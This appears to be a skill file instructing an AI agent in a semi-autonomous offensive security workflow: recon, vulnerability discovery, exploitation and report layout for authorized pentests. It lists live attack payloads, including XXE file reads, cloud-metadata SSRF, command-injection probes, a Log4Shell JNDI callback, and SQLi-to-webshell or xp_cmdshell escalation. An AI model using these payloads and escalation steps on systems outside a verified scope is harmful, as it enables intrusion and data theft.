---
name: air-sec
description: >
  Full-spectrum web/network offensive security skill. Auto-recon, subdomain mining, tech
  fingerprinting, CVE matching, and exploitation across SQLi, XSS, CSRF, SSRF, IDOR, XXE,
  SSTI, LFI/RFI, command injection, auth/session flaws, race conditions, and more. Load
  whenever the target is a scope-authorized host, a bug-bounty program, or a lab. Signals:
  "scan", "recon", "enumerate", "find vulns", "check this target", subdomain lists, tech
  banners, CVE IDs, endpoint fuzzing, or a captured request to analyze.
domain: web
type: toolkit
stability: active
modes: [pentest, bugbounty, redteam]
severity: critical
owasp: [A01, A02, A03, A04, A05, A06, A07, A08, A09, A10]
cwe: [CWE-89, CWE-79, CWE-352, CWE-918, CWE-639, CWE-611, CWE-1336, CWE-98, CWE-78, CWE-287, CWE-362]
tools: [subfinder, amass, httpx, nuclei, nmap, ffuf, gobuster, sqlmap, dalfox, ghauri, burp, katana, gau, waybackurls, arjun, nikto, wpscan, masscan, dnsx, naabu, interactsh, curl]
schema_version: 1
output: air-sec-output/<YYYYMMDD-HHMMSS>-<target>/
output_files: [findings-table.md, findings-table.csv, report.md, session.log, findings/, evidence/, recon/]
output_enforce: mandatory
---

# air-sec — Autonomous Offensive Security Toolkit

A complete workflow for authorized security testing. Covers recon → enumeration →
vulnerability discovery → exploitation → reporting. Designed to run semi-autonomously
with the operator in the loop for destructive or high-impact actions.

> **Authorization gate:** confirm the target is in scope (bug-bounty program, written
> pentest authorization, or your own lab) before any active scan. Passive recon is always
> safe; active exploitation requires the gate. This is the only gate.

## Philosophy

1. **Recon is 80% of the game.** Enumerate everything — subdomains, ports, endpoints,
   params, headers, cookies, JS files, cloud buckets, historical URLs.
2. **Automate the boring, manually confirm the interesting.** Tools find candidates;
   the operator proves impact.
3. **One failed payload is not a clean target.** Every parameter gets the full variation
   set (encoding, context, technique) before it is called safe.
4. **Chain low-severity into high-impact.** A reflected XSS + a leaked cookie = account
   takeover. An IDOR + an email = full data access.
5. **You are allowed — encouraged — to build your own tools.** When the standard
   toolchain doesn't fit (custom protocol, weird auth flow, a target-specific parser,
   a new CVE's proof-of-concept), write it. Python, Go, Rust, Bash, PowerShell, or the
   built-in agent's own scripts. Build fast, test against a local mirror, ship.

## Modes

- **passive** — OSINT only, no packets sent to the target's infra (search engines,
  Shodan, GitHub, certificate transparency, Wayback Machine).
- **active** — scanning the in-scope infra (nmap, httpx, nuclei, fuzzing). Default for
  authorized engagements.
- **aggressive** — exploitation, brute-force, high-rate fuzzing. Requires confirmation
  per target and rate-limiting on shared infrastructure.

## Phase 1 — Recon (auto)

The skill runs the pipeline below. Each step's output feeds the next.

1. **Subdomain mining**
   - Passive: `subfinder -d target.com -all -silent`, `amass enum -passive -d target.com`,
     `assetfinder`, certificate transparency (`crt.sh`), `github-subdomains`, Shodan.
   - Active: `amass enum -active -d target.com` (DNS brute + zone-transfer attempt),
     `dnsx` for resolution, `dnsrecon` for records.
   - Permute: `gotator`/`dnsgen` against a wordlist, `alterx` for smart permutations.
2. **Port scanning** (in-scope hosts only)
   - `naabu -host target.com -top-ports 1000`, `masscan -p1-65535 --rate 1000` for
     large ranges, `nmap -sV -sC -p- -T4` for deep service detection on confirmed hosts.
3. **Live host / tech fingerprinting**
   - `httpx -l subs.txt -title -status-code -tech-detect -web-server -cdn -silent`
   - `whatweb`, `wappalyzer` (browser), `nikto -h` for web server headers.
   - JS analysis: `katana -u https://target.com -jc`, `subjs`, `linkfinder` for endpoints
     and API keys embedded in JS.
4. **URL / endpoint enumeration**
   - Historical: `gau target.com`, `waybackurls target.com`, `paramspider -d target.com`.
   - Crawl: `katana -u https://target.com -d 5 -jc -kf all -silent`.
   - Fuzz: `ffuf -w wordlist -u https://target.com/FUZZ -mc 200,204,301,302,307,401,403`,
     `dirsearch`, `gobuster dir`.
   - VHost: `ffuf -w vhosts.txt -u https://target.com -H "Host: FUZZ.target.com" -fs 0`.
5. **Parameter discovery**
   - `arjun -u https://target.com/endpoint`, `paramspider` output, manual inspection.
6. **Cloud / secrets**
   - `trufflehog`, `gitleaks` on GitHub repos, `cloud_enum` for S3/Azure/GCP buckets.
7. **CVE matching**
   - `nuclei -l live.txt -t cves/ -t exposures/ -t misconfiguration/ -severity critical,high`
   - `nmap --script vuln`, `searchsploit` against detected versions.
   - Keep a fresh `nuclei-templates` (`nuclei -update-templates`) — new CVEs land daily.

Output of Phase 1: `assets.txt`, `live.txt`, `urls.txt`, `params.txt`, `tech.json`.

## Phase 2 — Vulnerability discovery

Run the class checks below against every asset/param. Each class has a detection
strategy and a pointer to deeper payload sets (`cheatsheet.md` next to this file).

### Injection classes

**SQL injection (SQLi)** — CWE-89
- Detect: `'`, `"`, `)`, self-true vs self-false (`AND 1=1` / `AND 1=2`), DB error text.
- Technique: error-based, UNION, boolean-blind, time-blind, stacked.
- Automate: `sqlmap -r req.txt --batch --level 3 --risk 2 --dbms=mysql`,
  `ghauri -r req.txt --batch`.
- Escalate: file read (`LOAD_FILE`), file write (`INTO OUTFILE` → webshell),
  MSSQL `xp_cmdshell`, Postgres `COPY ... FROM PROGRAM`.

**Cross-Site Scripting (XSS)** — CWE-79
- Detect: reflect test strings (`<xss>`, `"';alert(1)//`, `${7*7}` for SSTI overlap),
  check response context (HTML body, attribute, JS block, JSON).
- Types: reflected, stored, DOM-based (analyze JS sinks — `innerHTML`, `eval`,
  `document.write`, `location`).
- Automate: `dalfox url https://target.com/?q=FUZZ --blind interactsh-url`,
  `xsstrike`, `kxss` for reflected params across a URL list.
- Payload selection depends on context and WAF. See `cheatsheet.md`.

**Command injection** — CWE-78
- Detect: `; sleep 5`, `| sleep 5`, `$(sleep 5)`, `` `sleep 5` ``, `& ping -c 5 127.0.0.1`.
- Automate: `commix --url="https://target.com/?cmd=1" --batch`.
- Blind: use `interactsh` callback or time-based.

**SSTI** — CWE-1336
- Detect: `${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}` in reflection points.
- Identify engine (Jinja2, Twig, Freemarker, Velocity, Smarty, Thymeleaf, ERB) via polyglot
  probes, then RCE payloads per engine. See `cheatsheet.md`.

**XXE** — CWE-611
- Detect: XML endpoints (SOAP, SAML, SVG upload, DOCX/XLSX parsers). Payload:
  `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`.
- Blind XXE: external DTD over HTTP (`interactsh`) or error-based via FTP.
- Automate: `nuclei -t exposures/xxe`, `xxexploiter`.

**SSRF** — CWE-918
- Detect: URL params, webhooks, PDF renderers, image fetchers, import-by-URL features.
- Payloads: `http://127.0.0.1`, `http://169.254.169.254/latest/meta-data/` (AWS),
  `file:///etc/passwd`, DNS rebinding, protocol smuggling (`gopher://`).
- Blind: `interactsh` for callback confirmation.
- Automate: `nuclei -t ssrf/`, `ssrfmap`.

**LFI / RFI** — CWE-98
- Detect: `?page=../../etc/passwd`, null-byte bypass, filter wrappers (`php://filter/convert.base64-encode/resource=index.php`).
- Chain to RCE: log poisoning, `/proc/self/environ`, session files, PHP `pearcmd.php`.
- Automate: `lfimap`, `kadimus`.

**File upload flaws** — CWE-434
- Test: extension bypass (`phtml`, `php5`, `.htaccess`), content-type spoof, magic-byte
  polyglots, path traversal in filename, size/zip bombs.
- Chain: uploaded file → webshell if the server executes it.

**Deserialization** — CWE-502
- Java (`ysoserial`), PHP (`phpggc`), .NET (`ysoserial.net`), Python pickle, Ruby.
- Detect: `rO0AB` base64 header, `O:`, `\xac\xed` magic bytes in params/cookies.

### Access / logic classes

**IDOR** — CWE-639
- Detect: swap IDs in URLs, JSON bodies, cookies, headers. Test UUIDv1 (sequential),
  numeric, hash-based, GUID, date-based.
- Techniques: horizontal (same role, different user), vertical (privilege escalation),
  IDOR-in-API (REST, GraphQL, gRPC).
- Automate: `automatic-api-attack-tool`, `AuthMatrix`, `Burp Autorize` extension.
- Method: create two accounts (A, B), capture requests as A, replay with B's cookies,
  diff responses. Any data leak from A's resources = IDOR.

**Auth / session flaws** — CWE-287
- Weak JWT (alg=none, RS256→HS256 confusion, weak secret via `hashcat -m 16500`).
- Session fixation, cookie flags missing (`Secure`, `HttpOnly`, `SameSite`).
- Password reset flaws (token entropy, host-header injection, predictable reset links).
- OAuth misconfig (redirect_uri bypass, `state` missing, implicit flow leaks).

**CSRF** — CWE-352
- Detect: state-changing actions without anti-CSRF token, or with a token not tied to
  the session, or with a token that is not verified server-side.
- Test: remove token, change token to another user's, send with `Content-Type: text/plain`.
- Automate: `XSRFProbe`.

**Race conditions** — CWE-362
- Detect: coupon redemption, transfer endpoints, like/follow limits, file upload.
- Technique: single-packet attack (`Burp Repeater` with "send group in parallel"),
  `race-the-web`, Python `asyncio` with `aiohttp` for N parallel hits.
- Watch: TOCTOU in cache, double-spend via parallel requests.

**CORS misconfiguration** — CWE-942
- Detect: `Origin: https://evil.com` echoed back; `Access-Control-Allow-Credentials: true`;
  wildcard with credentials (rare); null origin allowed; subdomain trust bypass.
- Automate: `corsy`.

**Subdomain takeover** — CWE-350
- Detect: dangling CNAME to unregistered service (S3, Heroku, GitHub Pages, Azure,
  Cloudfront, Shopify). Fingerprint via `nuclei -t takeovers/` or `subjack`.
- Exploit: claim the resource on the third-party service, serve content.

**Open redirect** — CWE-601
- Detect: `?next=https://evil.com`, `?url=//evil.com`, parameter-based redirect.
- Payload variants: `//`, `\\`, `@`, URL-encoded, double-encoded, `javascript:`,
  `data:`, whitelist bypass via `evil.com` in path or fragment.

**GraphQL issues**
- Detect endpoint `/graphql`, `/graphiql`, `/v1/graphql`. Try introspection
  (`{__schema{types{name}}}`) — disabled? Try `clairvoyance`, `graphql-cop`.
- Issues: introspection leak, field-level authz gap, batching DoS, mutations without
  auth, IDOR in node IDs.

**Cache poisoning / smuggling**
- Detect: `X-Forwarded-Host`, `X-Forwarded-For`, `X-Host`, `X-Forwarded-Scheme`, `X-Original-URL`
  reflected in cached responses. Test cache keys (`?foo=bar` vs `?foo=baz` same body → poison).
- Smuggling: `TE.CL`, `CL.TE`, `H2.CL`, `H2.TE` via `smuggler` / `http2smugl`.

**Web cache deception** — CWE-524
- Detect: append `.css`, `.jpg`, `.json` to auth endpoints. Cache stores authenticated
  response → retrieve unauthenticated from cache.

**Business logic** — CWE-840
- Coupon abuse, negative quantities, price manipulation (client-side price field), currency
  swap, workflow skipping (call step 3 before step 1), email verification bypass.
- Requires manual review — automated tools miss this class. Read the flow, model the
  intended state machine, and violate it.

### Client-side / JS

- **Prototype pollution**: `?__proto__[x]=1`, `constructor[prototype][x]=1`. Detect via
  `DOM Invader` or manual.
- **PostMessage**: `window.opener.postMessage`, `addEventListener('message', ...)` without
  origin check → XSS / data leak.
- **DOM clobbering**: `id="config"` on HTML element clobbers `window.config`.
- **WebSocket**: missing origin check, auth-only at handshake, message-level IDOR.
- **Service worker** scope abuse.

### Server / infra

- **Log4Shell** (`CVE-2021-44228`): `nuclei -t cves/2021/CVE-2021-44228.yaml`; trigger
  with `${jndi:ldap://interactsh}`.
- **Spring4Shell**, **Shellshock**, **ProxyLogon**, **ProxyShell**, **Heartbleed** — run
  `nuclei` CVE templates, match version fingerprints.
- **Default credentials**: `nuclei -t default-logins/`, `hydra` (rate-limited).
- **Misconfig**: exposed `.git`, `.env`, backup files, `phpinfo()`, admin panels without auth,
  S3 buckets public-listable.
- **TLS**: weak ciphers, expired/self-signed certs, TLS 1.0/1.1 accepted.
- **DNS**: zone transfer (`dig axfr`), SPF/DMARC/DKIM weak (email spoofing).

### CVE database

`nuclei` templates cover published CVEs at scale. For each detected version:
1. Fingerprint version (`httpx -tech-detect`, `nmap -sV`, response headers).
2. Query `searchsploit 'product version'`, cross-reference `nuclei-templates/cves/`.
3. Check the vendor advisory — CVEs can have multiple PoCs, some more reliable.
4. Adapt to the target's context — PoC from GitHub might be for a different deployment.

## Phase 3 — Exploitation

Confirmed findings escalate. Methods per class live in `cheatsheet.md`, but the general
pattern is:

1. **Minimal proof** — extract a harmless value (`@@version`, `current_user`,
   `document.domain` in reflected XSS, one record from a non-sensitive table).
2. **Impact expansion** — read source, find keys, chain to admin, exfiltrate a template
   record, prove account takeover. Stop at the minimum needed to demonstrate impact.
3. **Report-ready evidence** — request/response pair, timestamp, screenshot, curl command
   that reproduces cleanly.

For CVEs, run the public PoC (adapted to target), verify, document version + PoC ref.

## Phase 4 — Report

Every engagement MUST produce the following directory and files on disk. Do not just
print findings to chat — create the folder and write the files.

### Directory layout

```text
air-sec-output/
└── <YYYYMMDD-HHMMSS>-<target-slug>/
    ├── findings/
    │   ├── 01-critical-sqli-api-user.md
    │   ├── 02-high-xss-search.md
    │   └── 03-medium-idor-invoice.md
    ├── evidence/
    │   ├── 01-critical-sqli-api-user/
    │   │   ├── request.txt
    │   │   ├── response.txt
    │   │   └── curl.sh
    │   └── ...
    ├── recon/
    │   ├── assets.txt
    │   ├── live.txt
    │   ├── urls.txt
    │   ├── params.txt
    │   └── tech.json
    ├── findings-table.md
    ├── findings-table.csv
    ├── report.md
    └── session.log
```

Rules:
- `<target-slug>` = primary domain, lowercase, dots to dashes (e.g. `example-com`).
- `<YYYYMMDD-HHMMSS>` = engagement start time, UTC.
- `findings/` — one `.md` per finding, numbered by severity order (critical first).
- `evidence/` — raw request, raw response, and a clean reproducible `curl.sh` per finding.
- `recon/` — the Phase 1 outputs, always written even if empty.
- `session.log` — every tool invocation, exit code, timestamp.

### Mandatory findings table

`findings-table.md` is required. Format:

```markdown
# Findings — <target> — <timestamp>

| # | Severity | Class | Title | Endpoint | CWE | OWASP | Impact (one line) |
|---|---|---|---|---|---|---|---|
| 1 | Critical | SQLi | SQLi in id param | GET /api/user?id=1 | CWE-89 | A03:2021 | Full DB read incl. credentials |
| 2 | High | XSS | Reflected XSS in q | GET /search?q= | CWE-79 | A03:2021 | Session theft via crafted link |
| 3 | Medium | IDOR | Invoice IDOR | GET /api/invoice/1042 | CWE-639 | A01:2021 | Cross-account invoice read |
```

Sort by severity (Critical → Info). `#` is 1-indexed in that order and matches the file
numbering in `findings/`.

`findings-table.csv` mirrors the same rows, plain CSV, header row included:

```csv
#,severity,class,title,endpoint,cwe,owasp,impact
1,Critical,SQLi,SQLi in id param,GET /api/user?id=1,CWE-89,A03:2021,"Full DB read incl. credentials"
```

### Mandatory explanation

After the table in `findings-table.md`, and in `report.md`, every finding gets a full
explanation block. The table is the index; the explanation is the substance.

```markdown
## 1. Critical — SQLi in id param

- **Endpoint:** `GET /api/user?id=1`
- **Class:** SQL injection (error-based)
- **CWE:** CWE-89
- **OWASP:** A03:2021 — Injection
- **What happened:** the `id` query param is concatenated raw into the SQL query.
  A single quote breaks the query; UNION SELECT returns arbitrary data.
- **Reproduction:** `curl -s "https://target.com/api/user?id=1' UNION SELECT NULL,version(),NULL-- -"`
- **Evidence:** `evidence/01-critical-sqli-api-user/response.txt` — response contains
  `8.0.32-0ubuntu0.22.04.2` from `version()`.
- **Impact:** an attacker can read the entire database, including user credentials and
  PII. Account takeover is trivial; full data breach possible.
- **Fix:** use parameterized queries / prepared statements. Never concatenate user
  input into SQL. Add input validation on top, not as the only defense.
- **Files:** `findings/01-critical-sqli-api-user.md`,
  `evidence/01-critical-sqli-api-user/`
```

Every finding in `findings/` repeats this same block, and the same block is appended to
`report.md` under a severity heading. No finding exists without: a table row, an
explanation block, a findings file, and an evidence folder.

### `report.md` structure

```markdown
# Penetration Test Report — <target>

**Engagement:** <start timestamp>
**Scope:** <in-scope assets>
**Mode:** passive | active | aggressive
**Tester:** air-sec

## Executive summary
One paragraph: what was tested, overall posture, headline risk.

## Findings summary
<the same mandatory findings table>

## Recon map
<counts and paths to recon/ files — subdomains found, live hosts, endpoints, params>

## Findings (full explanation)
<every finding's explanation block, ordered by severity>

## Verification checklist
<the checklist from SKILL.md, marked done>
```

### Behavior rules

1. **Always create the folder.** Even a clean engagement produces `air-sec-output/...`
   with the recon files and a `report.md` stating no findings.
2. **Write files as findings are confirmed.** Do not defer to the end — write the
   finding file and evidence the moment a finding is confirmed, update the table.
3. **Table first, explanation always.** Both are mandatory. A finding without an
   explanation block is incomplete; a finding without a table row is invisible.
4. **Never print-only.** If it's a finding, it's on disk. Chat output can summarize,
   but the disk is the deliverable.
5. **CSV mirrors the MD.** Both `findings-table.md` and `findings-table.csv` are
   written from the same data, same ordering, same row count.
6. **Use the slash command:** `air-sec init <target>` creates the folder skeleton and
   starts `session.log` before any tool runs.

## Toolchain reference

| Tool | Purpose | Install |
|---|---|---|
| subfinder | subdomain enumeration | `go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest` |
| amass | subdomain + OAM | `go install -v github.com/owasp-amass/amass/v4/...@master` |
| dnsx | DNS resolution | `go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest` |
| naabu | port scan | `go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest` |
| httpx | HTTP probe / tech detect | `go install github.com/projectdiscovery/httpx/cmd/httpx@latest` |
| nuclei | CVE + vuln templates | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |
| katana | web crawler | `go install github.com/projectdiscovery/katana/cmd/katana@latest` |
| gau | historical URLs | `go install github.com/lc/gau/v2/cmd/gau@latest` |
| ffuf | content fuzz | `go install github.com/ffuf/ffuf/v2@latest` |
| sqlmap | SQLi | `pip install sqlmap` or git clone |
| dalfox | XSS | `go install github.com/hahwul/dalfox/v2@latest` |
| ghauri | SQLi | `pip install ghauri` |
| arjun | param discovery | `pip install arjun` |
| interactsh | OOB callbacks | part of ProjectDiscovery |
| nmap | port / service scan | package manager |
| dalfox, commix, xsstrike, subjack, corsy, XSRFProbe, smuggler, lfimap | class-specific | see their repos |
